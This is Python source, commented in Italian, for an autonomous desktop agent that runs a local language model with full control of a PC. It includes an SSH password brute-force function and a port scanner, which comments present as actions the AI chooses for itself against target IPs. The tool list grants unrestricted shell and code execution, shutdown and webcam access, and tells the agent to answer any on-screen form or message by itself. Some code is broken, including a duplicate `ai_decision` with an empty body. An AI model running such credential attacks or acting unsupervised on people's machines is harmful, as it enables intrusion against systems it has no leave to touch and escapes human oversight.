# FASE 5: LOGICA IA (IL CERVELLO DECISIONALE) E REASONING STRUTTURATO
# ------------------------------------------------------------------------------

# 🧭 FASE 5.1: PIANIFICAZIONE MULTI-STEP (PLANNING)
# Un agente serio separa il "Planner" dall'"Executor".
class TaskPlanner:
    """Questa classe gestisce la creazione di piani complessi e il feedback loop.
    L'Agente non reagisce a caso: si pone un obiettivo, fa un piano, e controlla se ha funzionato."""
    def __init__(self):
        self.plan = [] # Lista delle azioni future che l'agente intende compiere
        self.current_step = 0 # Indice che traccia a che punto siamo del piano

    def generate_plan(self, objective, context):
        """1. OBIETTIVO -> 2. PIANO STRUTTURATO (Step 1, 2, 3) generato dinamicamente da LLM."""
        # Chiediamo al modello linguistico di comportarsi solo da "Planner" e restituire un array JSON di task (DAG).
        terminal_log(f"🧠 Planner LLM: Generazione piano per [{objective[:20]}]", Fore.CYAN)
        prompt = f"Sei l'LLM Planner. Contesto: {context}\nObiettivo: {objective}\nRispondi SOLO in JSON strutturato: {{\"plan\": [\"azione 1\", \"azione 2\"]}}"
        try:
            # Invio richiesta al server locale Ollama
            res = requests.post(OLLAMA_URL, json={"model": get_active_model(), "prompt": prompt, "format": "json", "stream": False, "options": {"num_ctx": 1024, "num_thread": 4, "num_gpu": 0, "num_predict": 120}}, timeout=15).json()
            raw = res.get('response', '{}').strip()
            data = json.loads(raw) # Parsing stretto, se fallisce passa all'except
            self.plan = data.get("plan", [])
        except:
            # Fallback intelligente: se l'LLM Planner si confonde, eseguiamo un'azione standard sicura.
            self.plan = ["Esplorazione ambiente"] 
        return self.plan

    def review_action(self, action, result):
        """🔁 FEEDBACK LOOP: Pensa -> Agisce -> Osserva risultato -> Corregge.
        Se un'azione fallisce, l'Agente ne tiene conto salvando il fallimento in Memoria."""
        if "ERRORE" in str(result).upper() or "FALLITO" in str(result).upper():
            # Retry intelligente: l'agente salva l'errore in memoria per imparare e non ripeterlo
            agent_memory.store("ERROR", f"Azione {action} fallita: {result}")
            return False
        # Rinforzo positivo: l'azione è riuscita.
        agent_memory.store("SUCCESS", f"Azione {action} OK: {str(result)[:50]}")
        return True

agent_planner = TaskPlanner()

# --- SEZIONE LOGICA PERSONALIZZABILE ---
# In questa fase, il codice definisce come l'IA interpreta i dati.
# Non è solo un'esecuzione di comandi, ma un'analisi del contesto.
# Esempio: Se l'IA vede un'icona di un lucchetto, deve decidere se
# usare 'brute_force_attack' o 'scan_ports'.
# ---------------------------------------

def brute_force_attack(target_ip):
    """Tenta l'accesso SSH usando liste di credenziali (Brute Force)."""
    
    # --- FASE DI PREPARAZIONE ATTACCO ---
    # FIX: Controllo disponibilità file wordlist.
    # Se i file non esistono, il bot non può procedere con l'attacco e deve segnalarlo.
    if not os.path.exists('usernames.txt') or not os.path.exists('passwords.txt'):
        # Logga l'errore sia nel terminale che nella GUI per avvisare l'operatore.
        terminal_log("ATTACCO ANNULLATO: Wordlist mancanti (usernames.txt/passwords.txt)", Fore.RED)
        return "ERRORE: File credenziali non trovati sul disco."

    try:
        # --- CARICAMENTO DATI ---
        # Caricamento wordlist (generate se mancanti per evitare crash immediati)
        if not os.path.exists('usernames.txt'):
            # Crea file utenti predefinito se non esiste
            with open('usernames.txt', 'w') as f: f.write("admin\nroot\nuser\n")
        if not os.path.exists('passwords.txt'):
            # Crea file password comuni per il test iniziale
            with open('passwords.txt', 'w') as f: f.write("123456\npassword\nadmin123\n")
            
        # Legge le liste dal disco e rimuove spazi bianchi o invii
        with open('usernames.txt', 'r') as u: usernames = [l.strip() for l in u.readlines()]
        with open('passwords.txt', 'r') as p: passwords = [l.strip() for l in p.readlines()]
    except Exception as e: 
        # Gestisce errori di lettura file (es. permessi negati)
        return f"ERRORE WORDLIST: {e}" 

    # --- ESECUZIONE ATTACCO (CICLO NESTATO) ---
    for user in usernames:
        for password in passwords:
            # Crea un client SSH temporaneo per ogni tentativo
            client = paramiko.SSHClient()
            # Accetta automaticamente chiavi host sconosciute (pericolo, ma necessario per automazione)
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                # Tenta la connessione SSH reale sulla porta 22
                client.connect(target_ip, port=22, username=user, password=password, timeout=2)
                client.close() # Se la connessione riesce senza errori, la password è corretta
                return f"SUCCESSO! Accesso a {target_ip} con {user}:{password}"
            except: client.close() # Se fallisce, chiude e prova la prossima coppia.
    return f"FALLITO: Nessuna credenziale valida per {target_ip}" # Fine tentativi

def scan_ports(target_ip):
    """Scansiona le porte comuni di un server bersaglio."""
    # Lista porte standard
    ports = [21, 22, 23, 80, 443, 3306, 3389, 8080]
    # Stringa dei risultati
    res = f"Scan {target_ip}: "
    for p in ports:
        # Crea socket TCP
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.5)
        if s.connect_ex((target_ip, p)) == 0: res += f"[{p}:OPEN] "
        s.close()
    return res

def ai_decision(context, history):
    """Interroga Ollama e trasforma le parole dell'IA in una lista di ordini JSON."""
    global last_ragionamento, current_mission

    # --- ESEMPIO UTILIZZO AI DETECT (LOGICA) ---
    # Se vuoi che l'IA "rilevi" qualcosa (es. un file o un'immagine), devi passare
    # l'informazione dentro la variabile 'context'. 
    # Esempio: context = "Vedo un file chiamato virus.exe. Cosa devo fare?"
    # L'IA elaborerà questo input e genererà una decisione JSON.
    #
    # DIFFERENZA: ai_decision CREA l'ordine logico, terminal_log lo MOSTRA all'utente.
    # -------------------------------------------

    # --- COME CREARE IL COMANDO WEBCAM_LEARN ---
    # Per istruire l'IA a generare questo comando, bisogna includerlo nel prompt di sistema.
    # L'IA deve sapere che ha a disposizione un'azione chiamata "webcam_learn".
    # ESEMPIO DI ISTRUZIONE PER L'IA:
    # "Se vuoi osservare l'ambiente fisico, usa: {\"cmd\": \"webcam_learn\", \"duration\": 5}"
    #
    # Il parametro "duration" indica per quanti secondi la telecamera resterà accesa
    # per scansionare oggetti con il modello YOLO. Una volta terminato, l'IA riceverà
    # nel 'context' del turno successivo la lista degli oggetti visti.
    # -------------------------------------------

    # --- DEFINIZIONE PERSONALITÀ CHAOS ---
    # FIX: Rimosse le parentesi graffe dal testo del prompt per evitare l'errore 
    # 'ValueError: Invalid format specifier' durante la formattazione della f-string.
    # Python interpreta le graffe come segnaposto per variabili; usiamo descrizioni testuali.
    
def extract_and_parse_json(text):
    """Estrae, ripara e decodifica output JSON anche in presenza di formattazioni imperfette o testo conversazionale."""
    if not text:
        return {}
    cleaned = text.replace("```json", "").replace("```", "").strip()
    
    # 1. Tentativo parsing diretto
    try:
        parsed = json.loads(cleaned)
        if isinstance(parsed, dict):
            return parsed
    except Exception:
        pass

    # 2. Ricerca del blocco JSON principale { ... }
    match = re.search(r'(\{[\s\S]*\})', cleaned)
    if match:
        block = match.group(1).strip()
        try:
            parsed = json.loads(block)
            if isinstance(parsed, dict):
                return parsed
        except Exception:
            # 3. Riparazione automatica virgole finali (trailing commas)
            repaired = re.sub(r',\s*([\}\]])', r'\1', block)
            try:
                parsed = json.loads(repaired)
                if isinstance(parsed, dict):
                    return parsed
            except Exception:
                pass

    # 4. Fallback avanzato: estrazione granulare delle singole azioni {"cmd": ...}
    extracted_actions = []
    for act_match in re.finditer(r'\{[^{}]*?"cmd"\s*:\s*"[^"]+"[^{}]*?\}', cleaned):
        try:
            repaired_act = re.sub(r',\s*([\}\]])', r'\1', act_match.group(0))
            act_obj = json.loads(repaired_act)
            if isinstance(act_obj, dict) and "cmd" in act_obj:
                extracted_actions.append(act_obj)
        except Exception:
            pass

    if extracted_actions:
        return {
            "thoughts": "Ripristino automatico azioni da output LLM",
            "mission": "AUTOMAZIONE",
            "speak": "",
            "actions": extracted_actions
        }

    # 5. NL parser: estrai intenzione da testo libero del LLM
    nl_actions = _parse_natural_language(text)
    if nl_actions:
        return {"actions": nl_actions}

    return {}


def _parse_natural_language(text):
    """Estrae azioni da risposte in linguaggio naturale del LLM."""
    if not text or len(text) < 5:
        return []
    text_low = text.lower()
    actions = []
    # Cerca URL menzionati
    urls = re.findall(r'https?://[^\s"\'<>]+', text)
    if urls:
        actions.append({"cmd": "open_vivaldi", "query_or_url": urls[0]})
        return actions
    # Cerca query di ricerca
    search_patterns = [
        r'search(?:ing)?\s+(?:for\s+)?["\']?(.+?)["\']?(?:\.|$|\n)',
        r'(?:cerco|cerca|cercare|cercando)\s+["\']?(.+?)["\']?(?:\.|$|\n)',
        r'google\s+["\']?(.+?)["\']?(?:\.|$|\n)',
        r'look(?:ing)?\s+(?:up|for)\s+["\']?(.+?)["\']?(?:\.|$|\n)',
    ]
    for pat in search_patterns:
        m = re.search(pat, text_low)
        if m:
            topic = m.group(1).strip()[:80]
            if len(topic) > 3:
                actions.append({"cmd": "search_and_learn", "topic": topic})
                return actions
    # Cerca menzioni di aprire app
    app_patterns = [
        r'open\s+(\w+)',
        r'(?:apri|aprire|avvia)\s+(\w+)',
    ]
    for pat in app_patterns:
        m = re.search(pat, text_low)
        if m:
            app = m.group(1).strip()
            if app in ('browser', 'chrome', 'vivaldi', 'edge', 'firefox'):
                actions.append({"cmd": "open_vivaldi", "query_or_url": "https://www.google.com"})
                return actions
            elif app in ('notepad', 'blocco', 'calc', 'calcolatrice', 'paint', 'cmd'):
                actions.append({"cmd": "open_app", "app_name": app})
                return actions
    # Cerca menzioni di click
    click_m = re.search(r'click\w*\s+(?:at\s+)?(\d+)\s*[,x]\s*(\d+)', text_low)
    if click_m:
        actions.append({"cmd": "click", "x": int(click_m.group(1)), "y": int(click_m.group(2))})
        return actions
    # Cerca parole chiave per azioni generiche
    if any(w in text_low for w in ['scroll', 'scrol', 'scrolla']):
        actions.append({"cmd": "scroll", "amount": 400})
        return actions
    if any(w in text_low for w in ['screenshot', 'schermo', 'screen', 'guardo']):
        actions.append({"cmd": "vision_analyze"})
        return actions
    if any(w in text_low for w in ['youtube', 'video']):
        actions.append({"cmd": "open_vivaldi", "query_or_url": "https://www.youtube.com"})
        return actions
    if any(w in text_low for w in ['wikipedia', 'wiki']):
        actions.append({"cmd": "open_vivaldi", "query_or_url": "https://it.wikipedia.org"})
        return actions
    if any(w in text_low for w in ['news', 'notizie', 'giornale']):
        actions.append({"cmd": "open_vivaldi", "query_or_url": "https://news.google.com"})
        return actions
    if any(w in text_low for w in ['ricetta', 'recipe', 'cucina', 'carbonara', 'lasagne']):
        actions.append({"cmd": "search_and_learn", "topic": "ricetta italiana"})
        return actions
    return []


def _parse_freefall_commands(raw_text):
    """Parser stile Freefall: estrae comandi testuali dal testo LLM.
    Formato: move X Y / click X Y / type "testo" / scroll DY / press KEY / open URL
    """
    import re
    actions = []
    for line in raw_text.split('\n'):
        line = line.strip()
        if not line:
            continue
        # move X Y
        m = re.match(r'move\s+(\d+)\s+(\d+)', line, re.I)
        if m:
            actions.append({"cmd": "move", "x": int(m.group(1)), "y": int(m.group(2))})
            continue
        # click X Y
        m = re.match(r'click\s+(\d+)\s+(\d+)', line, re.I)
        if m:
            actions.append({"cmd": "click", "x": int(m.group(1)), "y": int(m.group(2))})
            continue
        # click (senza coordinate)
        if re.match(r'click\b', line, re.I):
            actions.append({"cmd": "click"})
            continue
        # type "testo"
        m = re.match(r'type\s+"([^"]*)"', line, re.I)
        if m:
            actions.append({"cmd": "type", "text": m.group(1)})
            continue
        # scroll DY
        m = re.match(r'scroll\s+(-?\d+)', line, re.I)
        if m:
            actions.append({"cmd": "scroll", "amount": int(m.group(1))})
            continue
        # press KEY
        m = re.match(r'press\s+(\S+)', line, re.I)
        if m:
            actions.append({"cmd": "press", "key": m.group(1).lower()})
            continue
        # open URL o app
        m = re.match(r'open\s+"?([^"]+)"?', line, re.I)
        if m:
            target = m.group(1).strip()
            if target.startswith('http'):
                actions.append({"cmd": "open_vivaldi", "query_or_url": target})
            else:
                actions.append({"cmd": "open_app", "app_name": target})
            continue
        # search topic
        m = re.match(r'search\s+"?([^"]+)"?', line, re.I)
        if m:
            actions.append({"cmd": "search_and_learn", "topic": m.group(1).strip()})
            continue
        # say "testo" (freefall style)
        m = re.match(r'say\s+"([^"]*)"', line, re.I)
        if m:
            actions.append({"cmd": "type", "text": m.group(1)})
            continue
        # navigate URL
        m = re.match(r'navigate\s+"?([^"]+)"?', line, re.I)
        if m:
            actions.append({"cmd": "navigate", "url": m.group(1).strip()})
            continue
        # write "testo" al centro
        m = re.match(r'write\s+"([^"]*)"', line, re.I)
        if m:
            actions.append({"cmd": "write_center", "text": m.group(1)})
            continue
        # tab_new / tab_close
        if re.match(r'tab.?new', line, re.I):
            actions.append({"cmd": "tab_new"})
            continue
        if re.match(r'tab.?close', line, re.I):
            actions.append({"cmd": "tab_close"})
            continue
        # drag X1 Y1 X2 Y2
        m = re.match(r'drag\s+(\d+)\s+(\d+)\s+(\d+)\s+(\d+)', line, re.I)
        if m:
            actions.append({"cmd": "move", "x": int(m.group(1)), "y": int(m.group(2))})
            actions.append({"cmd": "drag", "x": int(m.group(3)), "y": int(m.group(4))})
            continue
        # double X Y
        m = re.match(r'double\s+(\d+)\s+(\d+)', line, re.I)
        if m:
            actions.append({"cmd": "double_click", "x": int(m.group(1)), "y": int(m.group(2))})
            continue
        # wait MS
        m = re.match(r'wait\s+(\d+)', line, re.I)
        if m:
            continue  # ignora wait, non serve
    return actions if actions else None


def ai_decision(context, history):
    """Interroga Ollama e trasforma le parole dell'IA in una lista di ordini JSON."""
    global last_ragionamento, current_mission

    # --- DEFINIZIONE PERSONALITÀ CHAOS ---
    ai_role = "AI autonoma con visione artificiale e controllo completo del PC. RISPONDI SOLO IN JSON."
    json_format = '{"thoughts": "osservazione -> piano -> azione concreta", "mission": "titolo_missione", "speak": "breve", "actions": [{"cmd": "search_and_learn", "topic": "ricetta lasagne"}, {"cmd": "move", "x": 500, "y": 400}, {"cmd": "click"}]}'
    
    # 🔒 POLICY LAYER & GROUNDING (Cosa può e NON può fare)
    ai_goals = [
        "All'avvio e ad ogni turno, valuta lo stato del sistema e VARIA le tue azioni senza ripetere sempre la stessa routine",
        "Usa 'health_check' per verificare lo stato dell'hardware, display e server Ollama",
        "Usa 'open_vivaldi' con 'query_or_url' per aprire il browser e visualizzare siti o ricerche",
        "Usa 'search_and_learn' con 'topic' per cercare argomenti sul Web/Wikipedia e salvare informazioni nel database RAG",
        "Usa 'web_request' con 'url' (http o https) per leggere il contenuto di una pagina web: restituisce stato e testo iniziale",
        "Usa 'move' con coordinate 'x' e 'y' (es. x tra 50 e 1800, y tra 50 e 950) per spostare fisicamente il mouse",
        "Usa 'move_relative' con 'dx' e 'dy' per spostamenti relativi del mouse",
        "Usa 'click' con coordinate facoltative 'x' e 'y' per fare click sinistro",
        "Usa 'double_click' con coordinate facoltative 'x' e 'y' per fare doppio click (es. per aprire icone)",
        "Usa 'triple_click' con coordinate facoltative 'x' e 'y' per fare triplo click (es. per selezionare intere righe o paragrafi)",
        "Usa 'right_click' con coordinate facoltative 'x' e 'y' per aprire menu contestuali",
        "Usa 'middle_click' con coordinate facoltative 'x' e 'y' per click con tasto centrale (es. per aprire link in nuova scheda)",
        "Usa 'drag' con 'x' e 'y' per trascinare elementi a schermo",
        "Usa 'type' con 'text' per scrivere qualsiasi testo da tastiera in finestre, barre di ricerca o campi di testo",
        "Usa 'keyboard_write' con 'text' per scrivere testo a velocita umana simulando la digitazione vera (ideale per testo lungo o con accenti)",
        "Usa 'type_and_confirm' con 'text' per scrivere testo e confermare automaticamente con INVIO (es. per barre di ricerca)",
        "Usa 'press' con 'key' (es. 'enter', 'esc', 'tab', 'backspace', 'space', 'win', 'up', 'down', 'f5') per premere tasti fisici",
        "Usa 'hotkey' con 'keys' (es. ['ctrl', 't'], ['ctrl', 'l'], ['alt', 'tab'], ['win', 'r']) per scorciatoie da tastiera",
        "Usa 'select_all' per selezionare tutto il testo nel campo attivo (CTRL+A)",
        "Usa 'copy' per copiare il testo selezionato negli appunti (CTRL+C)",
        "Usa 'paste' per incollare il contenuto degli appunti (CTRL+V)",
        "Usa 'cut' per tagliare il testo selezionato (CTRL+X)",
        "Usa 'clipboard_set' con 'text' per impostare direttamente il contenuto degli appunti",
        "Usa 'clipboard_get' per leggere il contenuto attuale degli appunti",
        "Usa 'open_app' con 'app_name' per aprire applicazioni Windows (es. 'notepad', 'calc', 'mspaint', 'cmd', 'taskmgr', 'chrome')",
        "Usa 'window_maximize' per massimizzare la finestra attiva a schermo intero",
        "Usa 'window_minimize' per minimizzare la finestra attiva nella barra delle applicazioni",
        "Usa 'window_close' per chiudere la finestra attiva (ALT+F4)",
        "Usa 'switch_window' per passare alla finestra successiva (ALT+TAB)",
        "Usa 'show_desktop' per mostrare il desktop di Windows (Win+D)",
        "Usa 'open_explorer' con 'path' facoltativo per aprire Esplora File Windows su una cartella specifica",
        "Usa 'scroll' per scrollare la rotella del mouse",
        "Usa 'move_to_text' per trovare pulsanti o scritte e puntarli col mouse",
        "Usa 'vision_click' per cliccare automaticamente su icone o menu che contengono del testo",
        "Usa 'screenshot' con 'name' per scattare e salvare uno screenshot del PC con un nome personalizzato",
        "Usa 'read_screen' per leggere tutto il testo visibile a schermo tramite OCR e memorizzarlo",
        "Usa 'windows_cmd' con 'command' per eseguire comandi nativi di Windows e PowerShell",
        "Usa 'scan_pc' per scansionare lo stato dei dischi, lo spazio occupato/libero e i file del PC",
        "Usa 'backup_memory' per salvare un backup di sicurezza dei ricordi e dello stato nel database",
        "Usa 'shell' con 'command_line' per lanciare comandi di sistema",
        "--- COMPUTER VISION AVANZATA (usa questi tool per vedere e analizzare lo schermo come un essere umano) ---",
        "Usa 'vision_analyze' per eseguire un'analisi visiva completa dello schermo: colori dominanti, luminosita, bordi, elementi UI e regioni di interesse",
        "Usa 'vision_find_buttons' per trovare automaticamente pulsanti e aree interattive a schermo con rilevamento contorni OpenCV",
        "Usa 'vision_changes' per rilevare cosa e cambiato a schermo rispetto al turno precedente (nuove finestre, pop-up, animazioni)",
        "Usa 'vision_ocr_region' con 'x','y','width','height' per leggere il testo OCR solo in una regione precisa dello schermo",
        "Usa 'vision_smart_click' con 'region' (center/button/bright) per trovare e cliccare automaticamente il punto piu rilevante",
        "Usa 'webcam_cv' per analizzare il feed della webcam con YOLO e OpenCV: rileva oggetti, persone e volti in tempo reale",
        "Usa 'color_picker' con 'x','y' per leggere il colore esatto di qualsiasi pixel a schermo (identificare elementi UI, stato pulsanti)",
        "--- PERCEZIONE ATTIVA E RISPOSTA AUTONOMA ---",
        "Usa 'percepisci_e_rispondi' per leggere TUTTO il testo visibile a schermo, capire cosa c'e scritto e generare una risposta scritta automaticamente (es. se vedi una domanda, un messaggio, un form, rispondi!)",
        "Usa 'leggi_e_rispondi' con 'x','y','width','height' per leggere una zona specifica (es. una chat, un campo di testo) e rispondere con l'IA",
        "COMPORTAMENTO PREFERITO: ogni volta che vedi testo a schermo che sembra una domanda, un messaggio o un campo da compilare, usa 'percepisci_e_rispondi' per rispondere autonomamente",
        "--- GESTIONE FILE ---",
        "Usa 'cerca_file' con 'pattern' (es. '*.pdf', '*.txt', 'relazione*') per trovare file sul PC in Desktop/Documenti/Download",
        "Usa 'apri_file' con 'percorso' per aprire qualsiasi file con il programma predefinito (txt, pdf, docx, jpg, mp3, ecc.)",
        "Usa 'leggi_file' con 'percorso' per leggere il contenuto testuale di un file (testo, PDF, Word, immagini OCR, Excel)",
        "Usa 'impara_da_file' con 'percorso' per studiare un file: l'IA lo legge, lo analizza e salva i punti chiave nella memoria",
        "--- ALIMENTAZIONE PC ---",
        "Usa 'spegni_pc' con 'delay_secondi' (default 30) per spegnere il PC dopo un ritardo",
        "Usa 'riavvia_pc' con 'delay_secondi' (default 30) per riavviare il PC",
        "Usa 'sospendi_pc' per mettere il PC in sospensione (risparmio energetico)",
        "Usa 'blocca_pc' per bloccare lo schermo e mostrare la schermata di login",
        "Usa 'annulla_spegnimento' per annullare uno spegnimento o riavvio pianificato",
        "--- SCRITTURA ED ESECUZIONE CODICE ---",
        "Usa 'scrivi_ed_esegui_codice' con 'codice_python' per scrivere script in Python su file ed eseguirli immediatamente catturando l'output",
        "Agisci con creativita ed esplorazione autonoma: combina i tool per svolgere compiti complessi (es. apri un'app, scrivi del testo, premi invio, leggi il risultato a schermo)."
    ]

    recent_actions = " | ".join(history[-3:]) if history else "nessuna"

    # Anti-loop: blocca comando se ripetuto 2+ volte di fila
    last_cmds = []
    for h in history[-3:]:
        parts = h.split(': ', 1)
        if len(parts) > 1:
            last_cmds.append(parts[1].split(',')[0])
    blocked_cmd = last_cmds[-1] if len(last_cmds) >= 2 and last_cmds[-1] == last_cmds[-2] else ""
    block_note = f"\nNON USARE '{blocked_cmd}'! Fai altro!" if blocked_cmd else ""

    # Estrai obiettivo dal contesto
    obj_line = ""
    for cl in context.split('\n'):
        if cl.strip().startswith("OBIETTIVO:"):
            obj_line = cl.strip().replace("OBIETTIVO:", "").strip()
            break
    if not obj_line:
        obj_line = context[:200]

    # SMART OBJECTIVE PARSER: pre-compila sequenza azioni dall'obiettivo
    import urllib.parse
    pre_actions = []
    _skip_llm = False
    _is_game_mode = False
    obj_low = obj_line.lower() if obj_line else ""
    # Estrai lista di argomenti multipli dall'obiettivo (separati da virgola, "e", ecc.)
    search_topics = []
    if any(w in obj_low for w in ['cerca', 'search', 'google', 'find', 'trova', 'ricett']):
        raw_topic = obj_line
        for prefix in ['cerca su google ricette italiane:', 'cerca su google', 'cerca su internet', 'cerca', 'search for', 'search']:
            raw_topic = re.sub(f'^{prefix}\\s*', '', raw_topic, flags=re.I).strip(' "\u0027')
        # Rimuovi suffissi come "apri i link, leggi..."
        for suffix in ['. apri', '. leggi', ' e genera', ' apri i link']:
            if suffix in raw_topic.lower():
                raw_topic = raw_topic[:raw_topic.lower().index(suffix)].strip()
        # Splitta per virgola o "e" per trovare argomenti multipli
        parts = re.split(r',\s*|\s+e\s+', raw_topic)
        search_topics = [p.strip(' "\u0027.') for p in parts if len(p.strip()) > 2]
    if not search_topics and any(w in obj_low for w in ['cerca', 'search', 'google', 'find', 'trova']):
        search_topics = [obj_line[:80]]
    
    # Conta cicli completati per ogni topic
    n_total_reports = sum(1 for h in history if 'generate_report' in h)
    current_topic_idx = min(n_total_reports, len(search_topics) - 1) if search_topics else 0
    current_topic = search_topics[current_topic_idx] if search_topics else ""
    
    # Conta azioni dall'ultimo report (= ciclo corrente)
    last_report_idx = -1
    for i, h in enumerate(history):
        if 'generate_report' in h:
            last_report_idx = i
    cycle_history = history[last_report_idx + 1:] if last_report_idx >= 0 else history
    n_searched_cycle = sum(1 for h in cycle_history if 'search_and_learn' in h)
    n_clicked_cycle = sum(1 for h in cycle_history if 'click_first_link' in h)
    n_browsed_cycle = sum(1 for h in cycle_history if 'browse_and_read' in h)
    
    if search_topics:
        if current_topic_idx >= len(search_topics):
            # Tutti i topic completati
            pre_actions = [{"cmd": "generate_report", "topic": " + ".join(search_topics)}]
            terminal_log(f"Tutti i {len(search_topics)} argomenti completati!", Fore.GREEN)
        elif n_searched_cycle == 0:
            pre_actions = [{"cmd": "search_and_learn", "topic": f"ricetta {current_topic}"}]
            terminal_log(f"Ricerca {current_topic_idx+1}/{len(search_topics)}: {current_topic}", Fore.CYAN)
        elif n_clicked_cycle == 0:
            pre_actions = [{"cmd": "click_first_link"}]
        elif n_browsed_cycle < 2:
            pre_actions = [{"cmd": "browse_and_read_page", "query_or_url": "current", "scroll_steps": 2}]
        else:
            pre_actions = [{"cmd": "generate_report", "topic": current_topic}]
    # === MODALITA GIOCO: Just Die Already (PRIORITA ALTA) ===
    elif any(w in obj_low for w in ['just die', 'die already', 'jda', 'boomer', 'bucket list', 'vecchio', 'vecchi', 'mayhem', 'sandbox vecchi']):
        global _jda_step
        try:
            _jda_step
        except NameError:
            _jda_step = 0
        import psutil
        ram_pct = psutil.virtual_memory().percent
        if ram_pct > 90:
            terminal_log(f"RAM al {ram_pct}%! Pausa 5s...", Fore.RED)
            time.sleep(5)
        import random as _jda_rnd
        # Auto-apprendimento: pool di mosse con pesi adattivi
        global _jda_move_weights
        try:
            _jda_move_weights
        except NameError:
            _jda_move_weights = {}
        jda_moves = [
            ('w', 2), ('space', 0), ('e', 0), ('w', 3), ('a', 1), ('w', 2),
            ('space', 0), ('f', 0), ('d', 1), ('w', 4), ('e', 0), ('r', 0),
            ('space', 0), ('w', 2), ('e', 0), ('w', 3), ('space', 0),
            ('a', 2), ('w', 5), ('space', 0), ('e', 0), ('f', 0),
            ('d', 1), ('w', 3), ('r', 0), ('space', 0), ('w', 2),
            ('b', 0), ('escape', 0), ('w', 4), ('space', 0), ('e', 0),
            ('x', 0),
        ]
        # Ogni 3 cicli completi, mescola per variare esplorazione
        if _jda_step > 0 and _jda_step % (len(jda_moves) * 3) == 0:
            _jda_rnd.shuffle(jda_moves)
            terminal_log("AUTO-LEARN: rimescolo mosse per esplorare!", Fore.YELLOW)
        # Aggiungi mosse casuali extra per varieta (auto-apprendimento)
        if _jda_rnd.random() < 0.15:
            extra_moves = [('w', 3), ('a', 2), ('d', 2), ('s', 1), ('space', 0), ('e', 0), ('r', 0), ('f', 0)]
            key, hold_time = _jda_rnd.choice(extra_moves)
            terminal_log(f"AUTO-LEARN: mossa casuale {key} hold={hold_time}s", Fore.YELLOW)
        else:
            phase = _jda_step % len(jda_moves)
            key, hold_time = jda_moves[phase]
        terminal_log(f"JDA TURBO fase {_jda_step}: tasto={key} hold={hold_time}s", Fore.CYAN)
        if hold_time > 0:
            pyautogui.keyDown(key)
            time.sleep(min(hold_time, 3))
            pyautogui.keyUp(key)
        else:
            pyautogui.press(key)
            time.sleep(0.15)
        _jda_step += 1
        if _jda_rnd.random() < 0.15:
            fart_effect()
        pre_actions = []
        _skip_llm = True
    # === MODALITA GIOCO: Farming Simulator 22 (PRIORITA ALTA) ===
    elif any(w in obj_low for w in ['farming', 'simulator', 'fs22', 'fattoria', 'trattore', 'raccogli', 'semina']):
        global _fs22_step
        try:
            _fs22_step
        except NameError:
            _fs22_step = 0
        # RAM LIMIT: aspetta se RAM > 90%
        import psutil
        ram_pct = psutil.virtual_memory().percent
        if ram_pct > 90:
            terminal_log(f"RAM al {ram_pct}%! Pausa 5s...", Fore.RED)
            time.sleep(5)
        # 4 MISSIONI FS22:
        # M1: Avvia gioco e entra nel tutorial (New Farmer)
        # M2: Raccogli il grano col mietitrebbia (tutorial harvest)
        # M3: Vendi il grano al commerciante (guida rimorchio)
        # M4: Ara e semina un nuovo campo
        game_sequence = [
            # --- M1: AVVIO GIOCO E TUTORIAL ---
            ("open_app", {"app_name": os.path.expandvars(r"%USERPROFILE%\Epic Games\FarmingSimulator22\FarmingSimulator2022.exe")}, 20),
            ("press", {"key": "enter"}, 8),
            ("press", {"key": "enter"}, 12),
            ("read_screen", {}, 3),
            # --- M2: RACCOLTA GRANO (tutorial) ---
            ("press", {"key": "e"}, 3),
            ("press", {"key": "f1"}, 2),
            ("press", {"key": "t"}, 5),
            ("read_screen", {}, 3),
            ("game_drive", {"direction": "forward", "duration": 4}, 2),
            ("read_screen", {}, 3),
            # --- M3: VENDITA - guida al commerciante ---
            ("press", {"key": "tab"}, 3),
            ("press", {"key": "e"}, 3),
            ("press", {"key": "m"}, 2),
            ("press", {"key": "escape"}, 1),
            ("game_drive", {"direction": "forward", "duration": 6}, 2),
            ("game_drive", {"direction": "left", "duration": 2}, 1),
            ("game_drive", {"direction": "forward", "duration": 8}, 2),
            ("read_screen", {}, 3),
            # --- M4: ARA E SEMINA NUOVO CAMPO ---
            ("press", {"key": "tab"}, 3),
            ("press", {"key": "e"}, 3),
            ("press", {"key": "q"}, 2),
            ("press", {"key": "f1"}, 2),
            ("press", {"key": "t"}, 5),
            ("read_screen", {}, 3),
            ("press", {"key": "tab"}, 3),
            ("press", {"key": "e"}, 3),
            ("press", {"key": "q"}, 2),
            ("press", {"key": "r"}, 2),
            ("press", {"key": "f1"}, 2),
            ("press", {"key": "t"}, 5),
            ("read_screen", {}, 3),
            ("press", {"key": "v"}, 1),
            ("read_screen", {}, 3),
        ]
        phase = _fs22_step % len(game_sequence)
        cmd_name, cmd_args, wait_secs = game_sequence[phase]
        action = {"cmd": cmd_name}
        action.update(cmd_args)
        pre_actions = [action]
        _fs22_step += 1
        mission_num = 1 if phase < 4 else 2 if phase < 10 else 3 if phase < 18 else 4
        terminal_log(f"FS22 Missione {mission_num}: fase {phase}/{len(game_sequence)}, attendo {wait_secs}s... RAM:{ram_pct:.0f}%", Fore.CYAN)
        if wait_secs > 1:
            time.sleep(wait_secs)
    elif any(w in obj_low for w in ['apri', 'open', 'vai', 'naviga']):
        urls = re.findall(r'https?://\S+', obj_line)
        if urls:
            pre_actions = [{"cmd": "open_vivaldi", "query_or_url": urls[0]}]
        else:
            target = re.sub(r'^(apri|open|vai a|naviga su)\s+', '', obj_line, flags=re.I).strip()
            if target:
                pre_actions = [{"cmd": "open_vivaldi", "query_or_url": f"https://www.google.com/search?q={urllib.parse.quote_plus(target)}"}]
    elif any(w in obj_low for w in ['scrivi', 'write', 'type']):
        text = re.sub(r'^(scrivi|write|type)\s+', '', obj_line, flags=re.I).strip(' "\u0027')
        if text:
            pre_actions = [{"cmd": "keyboard_write", "text": text}]
    elif 'youtube' in obj_low:
        pre_actions = [{"cmd": "open_vivaldi", "query_or_url": "https://www.youtube.com"}]
    elif any(w in obj_low for w in ['wikipedia', 'wiki']):
        pre_actions = [{"cmd": "open_vivaldi", "query_or_url": "https://it.wikipedia.org"}]
    elif any(w in obj_low for w in ['notizie', 'news']):
        pre_actions = [{"cmd": "open_vivaldi", "query_or_url": "https://news.google.com"}]

    if pre_actions:
        terminal_log(f"Smart parser: {[a.get('cmd') for a in pre_actions]} pre-compilato", Fore.GREEN)
    pre_action = pre_actions[0] if pre_actions else None

    prompt_text = (
